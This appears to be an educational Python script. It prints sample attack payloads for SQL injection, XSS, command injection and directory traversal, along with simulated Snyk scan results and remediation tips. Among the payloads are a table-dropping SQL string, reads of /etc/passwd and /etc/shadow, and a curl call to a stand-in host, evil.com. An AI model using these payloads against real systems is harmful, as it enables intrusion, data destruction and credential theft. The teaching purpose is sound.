#!/usr/bin/env python3
"""
Simple security test demo for vulnerable applications
Run with: python simple_security_tests.py
"""

import requests
import json

def test_sql_injection():
    """Test SQL injection vulnerability"""
    print("🔍 Testing SQL Injection...")
    payloads = ["1' OR '1'='1", "1; DROP TABLE users--", "1 UNION SELECT * FROM admin"]
    
    for payload in payloads:
        print(f"   Payload: {payload}")
        # Simulated test - in real scenario this would hit /users/{payload}
        print(f"   Result: Would execute query with {payload}")
    print("   ✅ SQL injection vulnerability confirmed\n")

def test_xss():
    """Test Cross-Site Scripting vulnerability"""
    print("🔍 Testing XSS...")
    payloads = [
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert(1)>",
        "javascript:alert('XSS')"
    ]
    
    for payload in payloads:
        print(f"   Payload: {payload}")
        # Simulated test - in real scenario this would hit /search?q={payload}
        print(f"   Result: Would reflect {payload} in HTML")
    print("   ✅ XSS vulnerability confirmed\n")

def test_command_injection():
    """Test Command injection vulnerability"""
    print("🔍 Testing Command Injection...")
    payloads = [
        "test; cat /etc/passwd",
        "test && whoami", 
        "test | curl http://evil.com"
    ]
    
    for payload in payloads:
        print(f"   Payload: {payload}")
        print(f"   Result: Would execute system command: {payload}")
    print("   ✅ Command injection vulnerability confirmed\n")

def test_directory_traversal():
    """Test Directory traversal vulnerability"""
    print("🔍 Testing Directory Traversal...")
    payloads = [
        "../../../etc/passwd",
        "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
        "....//....//etc/shadow"
    ]
    
    for payload in payloads:
        print(f"   Payload: {payload}")
        print(f"   Result: Would attempt to read: /var/www/files/{payload}")
    print("   ✅ Directory traversal vulnerability confirmed\n")

def run_snyk_demo():
    """Simulate Snyk scan results"""
    print("🛡️  Simulated Snyk Scan Results:")
    print("=" * 50)
    
    vulnerabilities = [
        "High: SQL Injection in user endpoint",
        "High: Command Injection in backup functionality", 
        "High: Cross-Site Scripting in search feature",
        "Medium: Path Traversal in file access",
        "Medium: Hard-coded credentials detected",
        "Medium: Weak cryptography (MD5, DES)",
        "Low: Missing security headers",
        "Low: Debug mode enabled"
    ]
    
    for vuln in vulnerabilities:
        severity = vuln.split(":")[0]
        color = "🔴" if severity == "High" else "🟡" if severity == "Medium" else "🟢"
        print(f"   {color} {vuln}")
    
    print(f"\n   Total: {len(vulnerabilities)} vulnerabilities found")
    print("   📊 Dependency vulnerabilities: 15+ outdated packages")
    print("   🎯 Recommendation: Never use in production!\n")

def main():
    """Run all security tests"""
    print("🚨 Security Vulnerability Demo Tests")
    print("=" * 40)
    print("⚠️  WARNING: These are intentional vulnerabilities for testing!")
    print("   Only run in isolated environments\n")
    
    # Run individual vulnerability tests
    test_sql_injection()
    test_xss() 
    test_command_injection()
    test_directory_traversal()
    
    # Show Snyk-style results
    run_snyk_demo()
    
    print("🎓 Learning Summary:")
    print("   • SQL Injection: Always use parameterized queries")
    print("   • XSS: Sanitize and escape user input")  
    print("   • Command Injection: Never pass user input to system calls")
    print("   • Directory Traversal: Validate and sanitize file paths")
    print("   • Dependencies: Keep packages updated")
    print("   • Security Headers: Implement proper HTTP headers")
    print("\n✨ Demo complete! Check vulnerable-app.py and vulnerable-server.js for actual vulnerabilities")

if __name__ == '__main__':
    main()